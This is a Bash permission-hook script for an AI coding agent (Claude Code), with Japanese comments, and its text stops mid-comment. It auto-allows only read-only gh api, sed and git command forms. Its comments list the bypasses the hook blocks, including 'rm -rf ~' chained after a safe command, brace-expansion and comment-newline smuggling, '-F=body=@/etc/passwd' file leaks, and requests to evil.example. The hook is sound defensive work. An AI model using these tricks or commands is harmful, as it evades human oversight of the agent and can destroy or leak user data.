#!/usr/bin/env bash
# PermissionRequest / PreToolUse hook helper:
# Bash の複合コマンドを &&/||/;/|/改行 で分割し、各セグメントが
# safe-prefix に該当するときだけ allow を返す。1 つでも該当しない
# セグメントがあれば `{}` を返して静的ルールに委譲する。
# PreToolUse で呼ばれたときは、allow にならず gh api が語として現れるコマンドに ask を返す
# (pretool_decision。静的 ask の `Bash(gh api *)` の代わり)。gh api の書き込みのうち、
# lib/gh-write-policy.sh が読み分けた形は allow / deny / 差し戻し (1 回目だけ deny) にする。
#
# Why segments instead of prefix-only:
#   現行フックは「コマンド先頭が gh api か」しか見ていないため、
#   `echo "..." && gh api ...` のような連結が auto-allow から
#   外れていた。一方で先頭以外を素通しすると `rm -rf foo && gh api ...`
#   のような不正連結も通ってしまう。各セグメントを safe-prefix に
#   照合することで両立する。
#
# Why the safe-prefix list is generated, not hardcoded:
#   静的 allow の `Bash(<cmd> *)` を変えるたびに hook の許容範囲も
#   同期させたいが、手で 2 箇所メンテすると必ずズレる。setup.sh が
#   settings.json から `Bash(<word>)` / `Bash(<word> *)` の単純パターン
#   だけを抽出して `segment-allow.prefixes` に書き出すことで、
#   静的 allow ⊇ hook 許容範囲 を build-time に保証する。
#   `git -C * status *` のような複合パターンは抽出から除外している。
#
# Scope: gh api ・ `git -C <path> <ホワイトリスト済みサブコマンド>` ・ git grep ・
# git add / commit (どのリポでも)・許可の一覧 (git-write-allow.list) に載ったリポへの git push の
# auto-allow を担う。どんなに safe-prefix を満たしていても、これらを 1 つも
# 含まないコマンドは passthrough し、静的ルールの ask 判定に委ねる。
# PreToolUse では、gh api と git の add / commit / push は allow にならなければ語として現れるだけで ask。
# コミットメッセージをヒアドキュメント・コマンド置換で渡す git commit は、1 回目だけ deny で差し戻す。
# 送り先の登録を書き換える git の操作 (git remote add / set-url・行き先を決める git config) は常に ask。
#
# Usage:
#   1) フック本体: stdin に Claude Code が渡す JSON を受け取り、
#      適切な PermissionRequest decision を stdout に出す。
#   2) セルフテスト: `bash segment-allow.sh --self-test`

set -euo pipefail

# build-time に setup.sh が生成する safe-prefix リスト。1 行 1 パターンで、
# 各行は bash の glob として `[[ "$seg" == $pattern ]]` で照合される。
# ファイルが無い場合は echo / printf / jq の最小セットへフォールバックし、
# setup.sh 未実行の状態でも壊れないようにする。
SAFE_PREFIX_FILE="${SAFE_PREFIX_FILE:-$HOME/.claude/hooks/segment-allow.prefixes}"

# has_dangerous_shape / tokenize_quoted / DOTFILES_SKILLS_DIR は
# escalate-unsafe-bash.sh と共有 (lib/ も ~/.claude/hooks/lib/ にリンクされる前提。setup.sh)。
source "$(dirname "${BASH_SOURCE[0]}")/lib/bash-safety.sh"
# gh api の書き込みの判定 (署名・下書きのレビュー・人に関係する書き込み)。gh-write-policy.sh と共有
source "$(dirname "${BASH_SOURCE[0]}")/lib/gh-write-policy.sh"

# 安全プレフィクスを配列に読み込む。コメント行 (# で始まる) と空行は無視。
load_safe_prefixes() {
  SAFE_PREFIXES=()
  if [ -r "$SAFE_PREFIX_FILE" ]; then
    local line
    while IFS= read -r line; do
      [ -z "$line" ] && continue
      case "$line" in '#'*) continue ;; esac
      SAFE_PREFIXES+=("$line")
    done < "$SAFE_PREFIX_FILE"
  else
    SAFE_PREFIXES=('echo' 'echo *' 'printf' 'printf *' 'jq *')
  fi
}

# セグメントの前後空白を取り除く
trim() {
  local s="$1"
  s="${s#"${s%%[![:space:]]*}"}"
  s="${s%"${s##*[![:space:]]}"}"
  printf '%s' "$s"
}

# クォート（' " `）を尊重しつつ &&, ||, ;, |, 改行 で分割する。
# trim 済み・空文字を除いたセグメントを NUL 区切りで stdout に出す。
# クォート内の演算子は分割されない。
#
# Why NUL 区切り: セグメント自身が改行を含みうる（`-f query='<改行>...'` の
# ような複数行クォート引数）。改行区切りで返すと呼び出し側の `read -r` が
# 1 セグメントを複数セグメントに割ってしまい、クエリ本文の断片が
# 「safe-prefix に無いコマンド」と誤判定されて allow が落ちる。
split_segments() {
  local cmd="$1"
  local i=0 len=${#cmd} ch next
  local in_single=0 in_double=0 in_backtick=0
  local seg=""
  # ダブルクォート内のバックスラッシュ連長: 偶数なら閉じクォートが活きる
  local bs_run=0

  _emit() {
    local t
    t="$(trim "$seg")"
    [ -n "$t" ] && printf '%s\0' "$t"
    seg=""
  }

  while [ "$i" -lt "$len" ]; do
    ch="${cmd:$i:1}"
    next=""
    if [ $((i+1)) -lt "$len" ]; then
      next="${cmd:$((i+1)):1}"
    fi

    if [ "$in_single" = 1 ]; then
      seg+="$ch"
      [ "$ch" = "'" ] && in_single=0
    elif [ "$in_double" = 1 ]; then
      seg+="$ch"
      if [ "$ch" = '\' ]; then
        bs_run=$((bs_run+1))
      elif [ "$ch" = '"' ]; then
        # 直前のバックスラッシュ列が偶数個ならクォート閉じ
        if [ $((bs_run % 2)) -eq 0 ]; then
          in_double=0
        fi
        bs_run=0
      else
        bs_run=0
      fi
    elif [ "$in_backtick" = 1 ]; then
      seg+="$ch"
      [ "$ch" = '`' ] && in_backtick=0
    else
      case "$ch" in
        "'") in_single=1; seg+="$ch" ;;
        '"') in_double=1; bs_run=0; seg+="$ch" ;;
        '`') in_backtick=1; seg+="$ch" ;;
        '\')
          # why エスケープされた 1 文字を持ち越す: クォート外の `\` は次の 1 文字を
          # リテラル化するので、そこに現れる改行は区切りではなく行継続になる。
          # 分割してしまうと、実 bash では 1 コマンドの引数だったトークンが
          # 独立セグメントとして safe prefix に照合され、素通りしうる。
          # 次の文字ごと seg に残せば改行はセグメント内に留まり、
          # has_unsafe_metachar がクォート外改行として unsafe に倒す。
          seg+="$ch"
          if [ -n "$next" ]; then
            seg+="$next"
            i=$((i+1))
          fi
          ;;
        '&')
          if [ "$next" = '&' ]; then
            _emit
            i=$((i+1))
          else
            seg+="$ch"
          fi
          ;;
        '|')
          if [ "$next" = '|' ]; then
            _emit
            i=$((i+1))
          else
            _emit
          fi
          ;;
        ';'|$'\n')
          # why 改行を `;` と同列に置く: bash では改行はコマンド区切りそのもので、
          # 区切りとして扱わないと複数行コマンドが 1 セグメントに潰れ、
          # has_unsafe_metachar のクォート外改行チェックに当たって中身が
          # 何であれ ask に倒れていた。分割してから 1 つずつ safe 判定する方が
          # 判定は精密になる（緩むのではなく、各行が個別に白名簿を通る）。
          # 行継続 `\<改行>` は上の '\' 分岐が食うのでここには来ない。
          _emit
          ;;
        *) seg+="$ch" ;;
      esac
    fi
    i=$((i+1))
  done
  _emit
}

# セグメント（trim 済み）がクォート外に危険なシェルメタ文字を含むか判定する。
# 0: 含む(危険) / 1: 含まない
#
# Why: 末尾 glob の prefix 照合はセグメント先頭のコマンド名しか守れない。
#   split_segments が分割するのは &&/||/;/|/改行 だけなので、単一 & (バックグラウンド)・
#   行継続 `\<改行>` で持ち越されたクォート外改行・$()・`` ` ``・サブシェル ()・
#   入出力リダイレクト < > は 1 セグメント内に
#   残り、`echo *` 等の safe prefix にマッチして素通りしてしまう。
#   例: `gh api foo & rm -rf ~` は 1 セグメントで `gh api ` 始まり扱いになる。
#   これらを含むセグメントは prefix が何であれ unsafe に倒す（構造の白名簿化）。
# 位置 $2 から「副作用の無いリダイレクト」が単語として始まっているかを判定する
# (純粋関数)。該当したら読み飛ばすべき文字数を _NOOP_REDIRECT_LEN に置く。
# 0: 該当 / 1: 非該当
#
# 対象は fd 複製の `2>&1` と /dev/null への出力破棄のみ。どちらもファイル生成も
# コマンド実行も伴わず、/dev/null は書き込みが常に捨てられる特殊デバイスなので
# リダイレクト先の変動もない。
#
# why 単語境界を要求する: 境界を見ないと `12>&1`(fd 12 の複製) の途中から
# 4 文字を消して先頭の `1` だけを残すような、実 bash の解釈とズレた読み方に
# なる。前後が空白か端であることを確かめてから読み飛ばす。
# why 長いリテラルを先に試す: `1>/dev/null` は前方境界チェックにより `>` の
# 位置からは一致しない（直前が `1` で空白でない）ので二重に読み飛ばされないが、
# 照合順を長い順にしておけば将来リテラルを増やしても同じ性質が保たれる。
# why 空白入り (`2> /dev/null`) を対象外にする: 既存の `2>&1` が `2>& 1` を
# 通さないのと揃える。読み飛ばしをリテラル一致に閉じておくほうが安全側。
_NOOP_REDIRECT_LEN=0
_is_word_bounded_noop_redirect() {
  local s="$1" i="$2" len="$3" lit n prev next
  _NOOP_REDIRECT_LEN=0
  if [ "$i" -gt 0 ]; then
    prev="${s:$((i-1)):1}"
    case "$prev" in ' '|$'\t') ;; *) return 1 ;; esac
  fi
  for lit in '2>/dev/null' '1>/dev/null' '&>/dev/null' '>/dev/null' '2>&1'; do
    n=${#lit}
    [ "${s:$i:$n}" = "$lit" ] || continue
    if [ $((i+n)) -lt "$len" ]; then
      next="${s:$((i+n)):1}"
      case "$next" in ' '|$'\t') ;; *) continue ;; esac
    fi
    _NOOP_REDIRECT_LEN="$n"
    return 0
  done
  return 1
}

# ' " ` のクォートは尊重するが、ダブルクォート内でも $ と ` は展開されるため危険とみなす。
# gh api の /tmp リダイレクト例外は、呼び出し側が > を剥がしてからこの関数に渡す。
#
# 例外: 単語として現れる `2>&1` と `>/dev/null` 系だけは読み飛ばす。fd の複製と
#   出力の破棄だけでファイル書き込みもコマンド実行も伴わないうえ、
#   `gh api ... 2>/dev/null | head` の形で多用するため。単語境界を要求するので
#   `&>file`（全出力をファイルへ）や `2>file` は従来通り検出される。読み飛ばすのは
#   一致したリテラルの長さちょうどなので、`2>&1 & rm -rf ~` のように後続に別の
#   メタ文字が続く形も取りこぼさない。
has_unsafe_metachar() {
  local s="$1"
  local i=0 len=${#s} ch
  local in_single=0 in_double=0 bs_run=0 _brace_rest _brace_body
  # リテラル扱いで通したブレース群が現在の語に出たか / その後にクォート外カンマが出たか。
  # 語が変わる (クォート外の空白) たびにリセットする。
  local brace_word=0 brace_comma=0
  while [ "$i" -lt "$len" ]; do
    ch="${s:$i:1}"
    # why リダイレクト開始文字だけを先に見る: この関数は 1 文字ずつ全体を走査する
    # ので、数千文字の GraphQL クエリでは関数呼び出しがそのまま本数になる。
    # 読み飛ばし候補が始まりうる文字に絞ってから判定関数を呼ぶ。
    if [ "$in_single" = 0 ] && [ "$in_double" = 0 ]; then
      case "$ch" in
        '2'|'1'|'>'|'&')
          if _is_word_bounded_noop_redirect "$s" "$i" "$len"; then
            i=$((i+_NOOP_REDIRECT_LEN))
            continue
          fi
          ;;
      esac
    fi
    if [ "$in_single" = 1 ]; then
      [ "$ch" = "'" ] && in_single=0
    elif [ "$in_double" = 1 ]; then
      if [ "$ch" = '\' ]; then
        bs_run=$((bs_run+1))
      elif [ "$ch" = '"' ]; then
        [ $((bs_run % 2)) -eq 0 ] && in_double=0
        bs_run=0
      elif [ "$ch" = '$' ] || [ "$ch" = '`' ]; then
        return 0
      else
        bs_run=0
      fi
    else
      case "$ch" in
        "'") in_single=1 ;;
        '"') in_double=1; bs_run=0 ;;
        '\')
          # why エスケープされた 1 文字を読み飛ばす: クォート外の `\` は次の 1 文字を
          # リテラル化する。読み飛ばさないと `\"` / `\'` が擬似的なクォート区間を開き、
          # その中の & > < ( ) が「クォート内だから安全」と誤判定されて素通りする。
          # 例: `echo \"a&rm -rf ~` は bash では `echo "a` をバックグラウンド実行して
          # `rm -rf ~` を走らせるが、`"` 以降をクォート内とみなすと `&` が見えず
          # `echo *` に一致して allow に落ちていた。
          # 逆にリテラル化された 1 文字は制御演算子になり得ないので、飛ばしても
          # 検出漏れは生まれない。
          if [ $((i+1)) -lt "$len" ]; then
            # `\<改行>` だけは例外。split_segments が行継続として分割せず
            # セグメント内に残す目印なので、ここで unsafe に倒して ask へ送る。
            [ "${s:$((i+1)):1}" = $'\n' ] && return 0
            i=$((i+1))
          fi
          ;;
        '{')
          # why 展開が起きるブレース群だけ落とす: bash のブレース展開は `{a,b}` /
          # `{1..3}` の形で 1 語を複数語へ増やすので、トークンの先頭を `{` にするだけで
          # フラグを bare トークンに偽装できる。`git grep {-O,-O}'echo x' pat` は
          # tokenize_quoted には `{-O,-O}echo x` という bare トークン 1 個に見えるが、
          # 実 bash では `-Oecho x` へ展開されて pager が起動する (echo の実行を実測)。
          # 同じ手で `gh api {-X,-X}DELETE ...` / `git -C {p,p} ...` のフラグ検査も
          # すり抜ける。
          #
          # 逆に中身が `[A-Za-z0-9_-]` だけのブレース群は展開されずリテラルのまま残る
          # (`,` も `..` も無いため。bash 3.2 / bash 5 / zsh で実測)。ここを落とすと
          # `gh api repos/{owner}/{repo}/...` が丸ごと ask になる — `{owner}` / `{repo}` /
          # `{branch}` は gh api の公式プレースホルダ (`gh api --help` に明記) で、
          # PR レビュー系スキルが既定でこの形を使う。`git rev-parse HEAD^{tree}` も同型。
          # 閉じ `}` が無い形は展開範囲が読めないので落とす。
          #
          # ただし「最初の `}` で群が閉じる」とは限らない。bash の brace_gobbler は
          # level 0 のクォート外カンマを 1 つ見るまで `}` を閉じ括弧として扱わないので、
          # 同じ語の後方にカンマ + `}` があると最初の `}` を跨いで展開される
          # (`git grep {-O}x,-O}'echo x' pat` → `-Oecho x` に展開されて pager が起動。
          # bash 3.2 / bash 5 で実測)。中身が alnum だけでも展開は起きるため、
          # ここでは「語の残りにクォート外カンマ + その後の `}` が無い」ことまで要る。
          # 判定は下の `,` / `}` / 空白の分岐に持ち越す (1 パスのまま済ませるため)。
          _brace_rest="${s:$((i+1))}"
          _brace_body="${_brace_rest%%\}*}"
          [ "$_brace_body" = "$_brace_rest" ] && return 0
          [ -z "${_brace_body//[A-Za-z0-9_-]/}" ] || return 0
          brace_word=1
          i=$((i+1+${#_brace_body}))
          ;;
        ',')
          # 語内にリテラル扱いしたブレース群があるときだけ意味を持つ。クォート内・
          # エスケープ済みのカンマは bash も数えないので、ここには届かない。
          [ "$brace_word" = 1 ] && brace_comma=1
          ;;
        '}')
          # カンマの後の `}` が群を閉じる = 展開が起きる。
          [ "$brace_comma" = 1 ] && return 0
          ;;
        '$'|'`'|'&'|'('|')'|'<'|'>') return 0 ;;
        '#')
          # why 語頭の # を落とす: bash は語頭の # から行末までを読み捨てるが、この関数と split_segments は
          # コメントを知らない。`echo x # '<改行>rm -rf /tmp/zz #'` は、ここではクォート内の改行に見えて
          # 1 セグメントに収まるが、bash はコメントを改行で閉じて次の行の rm を実行する。
          if [ "$i" = 0 ]; then return 0; fi
          case "${s:$((i-1)):1}" in ' '|$'\t') return 0 ;; esac
          ;;
        ' '|$'\t')
          # クォート外の空白は語の境界。bash のブレース展開は語をまたがない。
          brace_word=0
          brace_comma=0
          ;;
        *) [ "$ch" = $'\n' ] && return 0 ;;
      esac
    fi
    i=$((i+1))
  done
  return 1
}

# `gh api graphql` セグメント（trim 済み前提）が read-only と確認できるか判定する。
# 0: safe / 1: not safe
#
# Why 専用判定: GraphQL は参照クエリでも本文を `-f query=...` で渡す必要があり、
#   汎用の書き込みフラグ判定（-f/-F を一律 write とみなす）だと introspection の
#   ような純粋な参照まで必ず ask に落ちる。
# Why `mutation` 文字列を軸にする: GraphQL の書き込みは mutation operation でしか
#   起こせず、mutation は必ず `mutation` キーワードを伴う（キーワード省略の
#   shorthand `{...}` は spec 上 query 固定）。よって「セグメントのどこにも
#   mutation が現れない」と言えれば、そのリクエストは読み取りに限られる。
#   エイリアスやフラグメント経由で mutation を呼ぶ抜け道は GraphQL には無い。
# 値が読めない形（--input / -F の @file・@-）は「mutation が無い」を証明できないので
# 一律 unsafe。--method も GraphQL では不要なうえ判定面を増やすだけなので弾く。
# unsafe と判定した理由を SEG_WHY に残す。PreToolUse の ask の理由文に載せる。
# why 戻り値ではなく変数: 判定関数は真偽を返すのが本務で、呼び出し側は `|| return 1` で
# 連鎖させている。理由を stdout に出すとサブシェルで受けることになり、全 Bash 呼び出しで
# 走る判定にプロセス起動が増える。最初に見つけた理由だけを残すのは、後段の汎用的な理由で
# 具体的な理由を上書きしないため (評価の単位ごとに evaluate_command が空に戻す)。
SEG_WHY=''
_why() {
  [ -n "$SEG_WHY" ] || SEG_WHY="$1"
}

# 純粋変換: gh api のセグメントをトークンに分け、値を取らない短縮フラグの連結をほどく。
# why: pflag は `-iX DELETE` / `-iXDELETE` / `-iF title=x` / `-iH 'X: y'` を `-i` + `-X ...` 等として
# 解釈する (gh 2.98 で `gh api zen -iX GET` が通ることを実測)。ほどかずに見ると `-iX` は未知の
# トークンとして読み飛ばされ、メソッド・フィールド・ヘッダの検査を丸ごとすり抜けて書き込みが allow になる。
# gh api の値を取らない短縮フラグは `-i` (--include) だけ。cobra の `-h` も念のため同じに扱う
# (存在しなくても gh がエラーで止まるだけで、ほどいて困ることはない)。
_gh_tokens() {
  local t
  while IFS= read -r t; do
    while [[ "$t" == -[ih]?* ]]; do
      printf '%s\n' "-${t:1:1}"
      t="-${t:2}"
    done
    printf '%s\n' "$t"
  done < <(tokenize_quoted "$1")
}

# 純粋判定: -H / --header で渡すヘッダがすべて Accept なら 0 (ヘッダ無しも 0)。
# why Accept だけ: `-H "Accept: application/vnd.github.raw"` はファイルの中身を取る読み取りで多用する。
# それ以外のヘッダは、gh が GET を送ってもサーバが別メソッドとして扱う実装がある
# (X-HTTP-Method-Override / X-HTTP-Method 等)。GitHub が解釈するかは確かめていないので、
# 名前を列挙して弾くのではなく、読み取りと言える Accept 以外を一律で認めない。
_gh_headers_ok() {
  local t v pending=0
  while IFS= read -r t; do
    if [ "$pending" = 1 ]; then
      pending=0; v="$t"
    else
      case "$t" in
        -H|--header) pending=1; continue ;;
        --header=*) v="${t#--header=}" ;;
        -H*) v="${t#-H}" ;;
        *) continue ;;
      esac
    fi
    v="${v%%:*}"
    v="${v#"${v%%[![:space:]]*}"}"; v="${v%"${v##*[![:space:]]}"}"
    case "$v" in [Aa][Cc][Cc][Ee][Pp][Tt]) ;; *) _why "Accept 以外のヘッダを付けている (${v})"; return 1 ;; esac
  done < <(_gh_tokens "$1")
  # 値の無い -H (末尾) は gh がエラーにするが、読み取りとは言えないので落とす
  [ "$pending" = 0 ] || { _why '値の無い -H で終わっている'; return 1; }
}
is_safe_gh_graphql() {
  local seg="$1"
  local t v pending=0

  # why トークン分割前に全体を見る: 複数行クエリはトークン内の改行で
  # tokenize_quoted の出力が複数行に割れ、2 行目以降が「フラグでもフラグの値でもない
  # トークン」として素通りする。`-f query='<改行>mutation {...}'` で検査をすり抜ける
  # ため、mutation 判定はトークン化に依存させない。
  # 大小文字無視で弾くので `__type(name:"Mutation")` のような参照も落ちるが、
  # false positive は ask に落ちるだけで実害が無い。
  # クォート・エスケープ・行継続を消した文字列でも見る。bash は `'mutatio'n` / `mutatio\n` /
  # `'mut''ation'` を 1 語に連結して `mutation` として gh に渡すので、生の文字列だけでは見逃す。
  # 改行も丸ごと消す (行継続だけでなくクォート内の改行も繋がるが、mutation の検出が増える側にしか倒れない)。
  # why tr: bash 3.2 の ${s//…} は長い文字列で極端に遅く、PermissionRequest 側には長さの上限が無い。
  local flat
  flat="$(printf '%s' "$seg" | LC_ALL=C tr -d "\\\\\\n'\"\`")"
  case "$seg $flat" in
    *[Mm][Uu][Tt][Aa][Tt][Ii][Oo][Nn]*) _why 'graphql の本文に mutation (書き込み) が現れる'; return 1 ;;
  esac
  _gh_headers_ok "$seg" || return 1

  while IFS= read -r t; do
    if [ "$pending" = 1 ]; then
      pending=0
      _gh_graphql_value_ok "$t" || return 1
      continue
    fi
    case "$t" in
      # --hostname は送信先ホストを差し替える (https://<host>/api/graphql へ飛ぶ)。
      # REST 側と違いエンドポイントは graphql 固定なので、host 差し替えだけが
      # 外部への送信路になる。
      -X*|--method*) _why 'graphql に -X / --method を指定している'; return 1 ;;
      --input*)      _why '--input で本文をファイルから送る (mutation か検査できない)'; return 1 ;;
      --hostname*)   _why '--hostname で送信先ホストを差し替えている'; return 1 ;;
      -f|-F|--field|--raw-field) pending=1 ;;
      --field=*)     v="${t#--field=}";     _gh_graphql_value_ok "$v" || return 1 ;;
      --raw-field=*) v="${t#--raw-field=}"; _gh_graphql_value_ok "$v" || return 1 ;;
      # why 先頭の `=` を剥がす: pflag の短縮形は `-F=key=value` も
      # `-Fkey=value` と同じに解釈する (`gh api graphql -F=query=@file` が実際に
      # 通ることを実測)。剥がさないと値が `=query=@file` になり、
      # _gh_graphql_value_ok が key を `` / val を `query=@file` と読んで
      # 先頭 `@` 判定をすり抜ける。ファイル本文はセグメントに現れないので
      # mutation スキャンも効かず、任意の mutation が allow で通ってしまう。
      -f?*|-F?*)     v="${t#-?}"; v="${v#=}"; _gh_graphql_value_ok "$v" || return 1 ;;
    esac
  done < <(_gh_tokens "$seg")

  # 末尾がフラグだけで値が続かない形は解釈できないので unsafe に倒す。
  [ "$pending" = 0 ] || { _why '値の無いフラグで終わっている'; return 1; }
}

# `key=value` 形式のフィールド指定が検査可能な値かを判定する。
# 0: ok / 1: not ok
_gh_graphql_value_ok() {
  local kv="$1" val
  # gh のフィールド指定は必ず key=value 形式（gh api --help）。そうでない値は
  # フラグの取り違え（`-f -X POST` のように次のフラグを値として食う形）を意味し、
  # 何が送られるか読めないので解釈不能として弾く。
  case "$kv" in
    *=*) val="${kv#*=}" ;;
    *)   _why "-f / -F の値が key=value の形でない (${kv})"; return 1 ;;
  esac
  # -F は値が @ で始まるとファイル / stdin から読み込む（gh api --help）。中身を
  # 検査できないので弾く。-f は @ を展開しないが、区別せず落とした方が判定が
  # 単純で、`-f key=@x` を実際に使う場面も無い。
  case "$val" in '@'*) _why "-f / -F の値がファイルか標準入力の参照で、中身を検査できない (${kv})"; return 1 ;; esac
  return 0
}

# `gh api <REST エンドポイント>` セグメント（trim 済み前提）が read-only と
# 確認できるか判定する。0: safe / 1: not safe
#
# Why 専用判定に切り出した: 以前は「-X* / --method* / -f* / -F* / --field* /
#   --raw-field* / --input* のどれも含まない」ことだけを見ていた。この形は
#   `gh api -X GET repos/o/r/contents/x --jq '.content'` のような純粋な読み取りも
#   一律 unsafe にする。実ログでは gh api 由来の unsafe セグメント 165 件のうち
#   68 件が `-X GET` / `--method GET` の読み取りだった。
#
# Why セグメントに `://` があれば無条件 unsafe: gh api はエンドポイントに scheme
#   付き URL を書くと GitHub ではなく任意のホストへリクエストを送る (127.0.0.1 の
#   listener で受信を実測)。同じリポジトリの escalate-unsafe-bash.sh が非 localhost
#   の curl を ask に格上げしている方針と食い違うので塞ぐ。トークン位置ではなく
#   セグメント全体を見るのは、値を取るフラグ (-H / -q / -t 等) の arity を hook が
#   知らずに済ませるため。arity を取り違えるとエンドポイント位置の判定がずれて
#   `gh api -H "X: y" https://evil.example/x` が素通りする。
#
# Why メソッドは「出現した全部が GET」を要求する: pflag は同じフラグを複数回
#   渡すと後勝ちなので、1 つ GET を見た時点で確定させると `-X GET -X DELETE` を
#   通す。後勝ちの検証には実際に DELETE を飛ばす必要があるため、順序を知らなくても
#   安全側に倒れる条件にしている。
#
# Why GET 明示時だけ -f / -F を通す: gh api --help に「パラメータを足すとメソッドが
#   POST に切り替わる。GET のクエリ文字列として送るには --method GET を使う」と
#   明記されている。GET が明示されていればパラメータはクエリ文字列でボディではない。
#   値の検査は graphql 側と同じ _gh_graphql_value_ok に委ね、@file / @- を落とす
#   (ローカルファイルの中身がクエリに乗って外部へ出る形なので GET でも通さない)。
#
# 残る誤差: 値を取るフラグの値が偶然 `-X` で、その次が `GET` だと saw_method が
#   立つ (`gh api -q -X GET -f k=v`)。この形は実際の gh ではエンドポイントが
#   リテラル `GET` になり、エンドポイントを選ぶには bare トークンが 2 つ必要で
#   gh 自身の引数個数チェックに落ちる。書き込み先を選べないので実害にならない。
is_safe_gh_rest() {
  local seg="$1"
  local t fv pending='' saw_method=0 bad_method='' has_field=0

  case "$seg" in *'://'*) _why 'エンドポイントが URL で、GitHub 以外のホストへ送れる'; return 1 ;; esac
  _gh_headers_ok "$seg" || return 1

  # why トークン化前に改行を弾く: tokenize_quoted は改行を含むトークンでも出力を
  # 改行区切りにするため、クォート内改行を持つ値が呼び出し側の `read -r` で複数
  # トークンに割れる。`-f 'title=x<改行>-X<改行>GET'` は「値 title=x」+「-X」+
  # 「GET」と読まれ、実際には GET 指定の無い POST (= 書き込み) なのに
  # 「GET 明示 + パラメータ」に見えて allow で通ってしまう。クォート外の改行は
  # split_segments が既に分割済みなので、ここに残る改行は必ずトークン内側。
  # is_safe_sed / is_safe_git_c と同じ扱いに揃える。
  case "$seg" in *$'\n'*) _why 'クォート内に改行があり、引数の区切りを判定できない'; return 1 ;; esac

  while IFS= read -r t; do
    if [ -n "$pending" ]; then
      case "$pending" in
        # 空の値も GET 以外として残す (空のまま入れると「GET 以外なし」と区別できず通ってしまう)
        method) saw_method=1; [ "$t" = 'GET' ] || bad_method="${bad_method:-${t:-(空)}}" ;;
        field)  has_field=1;  _gh_graphql_value_ok "$t" || return 1 ;;
      esac
      pending=''
      continue
    fi
    case "$t" in
      # ボディ送信と送信先ホストの差し替えは値を検査できないので一律 unsafe。
      --input*)      _why '--input でボディをファイルから送る (中身を検査できない)'; return 1 ;;
      --hostname*)   _why '--hostname で送信先ホストを差し替えている'; return 1 ;;
      -X|--method)   pending=method ;;
      --method=*)    saw_method=1; fv="${t#--method=}"; [ "$fv" = 'GET' ] || bad_method="${bad_method:-${fv:-(空)}}" ;;
      -X?*)          saw_method=1; [ "${t#-X}" = 'GET' ]        || bad_method="${bad_method:-${t#-X}}" ;;
      -f|-F|--field|--raw-field) pending=field ;;
      --field=*)     has_field=1; _gh_graphql_value_ok "${t#--field=}"     || return 1 ;;
      --raw-field=*) has_field=1; _gh_graphql_value_ok "${t#--raw-field=}" || return 1 ;;
      # why 先頭の `=` を剥がす: is_safe_gh_graphql と同じ pflag の短縮形 quirk。
      # `-F=body=@/etc/passwd` を剥がさずに渡すと @ 判定をすり抜け、GET 明示さえ
      # あればローカルファイルの中身がクエリ文字列に乗って外部へ出てしまう。
      -f?*|-F?*)     has_field=1; fv="${t#-?}"; _gh_graphql_value_ok "${fv#=}" || return 1 ;;
    esac
  done < <(_gh_tokens "$seg")

  # 末尾がフラグだけで値が続かない形は解釈できないので unsafe に倒す。
  [ -z "$pending" ] || { _why '値の無いフラグで終わっている'; return 1; }
  [ -z "$bad_method" ] || { _why "メソッドが GET 以外 (${bad_method})"; return 1; }
  # パラメータを足すとメソッドは POST になる。GET の明示が無ければ通せない。
  [ "$has_field" = 0 ] || [ "$saw_method" = 1 ] \
    || { _why '-f / -F でパラメータを渡していて、-X GET の明示が無いので POST になる'; return 1; }
  return 0
}

# `sed ...` セグメント（trim 済み前提）が「行範囲の表示だけ」と確認できるか判定する。
# 0: safe / 1: not safe
#
# Why 専用判定: 静的 allow の `Bash(sed *)` は glob 照合なので
#   `sed -n '60,90p'` と `sed -i '' 's/x/y/' ~/.zshrc` を区別できない。
#   `Bash(sed -n *)` に絞っても `sed -n -i.bak 's/x/y/' f` が同じ glob に一致する。
#   引数の意味を見ないと読み書きを分けられないので gh api と同じく hook が負う。
#
# Why ブラックリストではなくホワイトリスト: sed の副作用の口は `-i` だけではない。
#   スクリプト本文の `w file` / `s///w file` は任意ファイルへ書き出し、GNU sed の
#   `e` コマンドと `s///e` フラグはシェルコマンドを実行する (BSD には無い)。
#   フラグだけ見る判定はこれらを丸ごと素通りさせ、実装や版が変わるたびに黙って
#   穴が開く。「数値アドレス + p」しか受理しなければ、w も e も s も文字として
#   現れる余地そのものが無くなる。
#
# Why -n 以外のフラグを一律拒否する: 引数を取るフラグが混ざると「次のトークンは
#   何か」の解釈が必要になり、それが実装で食い違う。BSD の `-i` は次の引数を拡張子
#   として食い、`-e` はスクリプトを食う。`-l` は BSD では引数なし(行バッファリング)
#   だが GNU では数値を取る(l コマンドの折り返し幅)。-n 以外を落とせば arity を
#   解釈する必要そのものが消える。無害な `-E` / `-u` も、受理面を広げるほど
#   「表示しかしない」証明が長くなるので入れない。
is_safe_sed() {
  local seg="$1"

  # why トークン化前に改行を弾く: tokenize_quoted は改行を含むトークンでも
  # 出力を改行区切りにするため、クォート内改行を持つスクリプトが呼び出し側の
  # `read -r` で複数トークンに割れる。`sed -n '1,5p<改行>w /tmp/x'` は
  # 「スクリプト `1,5p`」+「入力ファイル名 `w /tmp/x`」と読まれ、実際には
  # sed の w コマンド (任意ファイルへの書き出し) や GNU の e コマンド
  # (シェルコマンド実行) が allow で通ってしまう。is_safe_gh_graphql が
  # mutation 判定をトークン化に依存させないのと同じ理由で、ここでは
  # 改行を含むセグメントそのものを受理しない。
  case "$seg" in
    *$'\n'*) return 1 ;;
  esac

  # 数値アドレス (+ 最終行 `$`) を p で表示するだけのスクリプト。
  # `/re/p` を含めない: 区切り文字の変更 (`\%re%p`) やエスケープの解釈が必要になり、
  # 「スクリプトに w / e が現れない」を機械的に言えなくなる。
  local script_re='^[0-9]+(,([0-9]+|\$))?p$'
  local t first=1 saw_n=0 saw_script=0

  while IFS= read -r t; do
    if [ "$first" = 1 ]; then
      first=0
      # `/usr/bin/sed` や `command sed` は対象外 (素の sed だけを見る)。
      [ "$t" = 'sed' ] || return 1
      continue
    fi
    case "$t" in
      -n|--quiet|--silent) saw_n=1 ;;
      # `-` (標準入力オペランド) もここで落ちる。読み取り専用だが受理面を
      # 増やさない方針に倒す。
      -*) return 1 ;;
      *)
        # sed は最初の非フラグオペランドをスクリプトとして解釈する。2 個目以降は
        # 入力ファイル名で、読むだけなので受理する (cat * / head * が任意パスで
        # 静的 allow 済みなのと揃える)。
        if [ "$saw_script" = 0 ]; then
          [[ "$t" =~ $script_re ]] || return 1
          saw_script=1
        fi
        ;;
    esac
  done < <(tokenize_quoted "$seg")

  [ "$saw_n" = 1 ] && [ "$saw_script" = 1 ]
}

# `git -C <path> <ホワイトリスト済みサブコマンド> ...` を構造判定する。
#
# why 静的 allow ではなく hook で見るか:
#   `Bash(git -C * status)` は glob 照合なので `*` が空白をまたぎ、
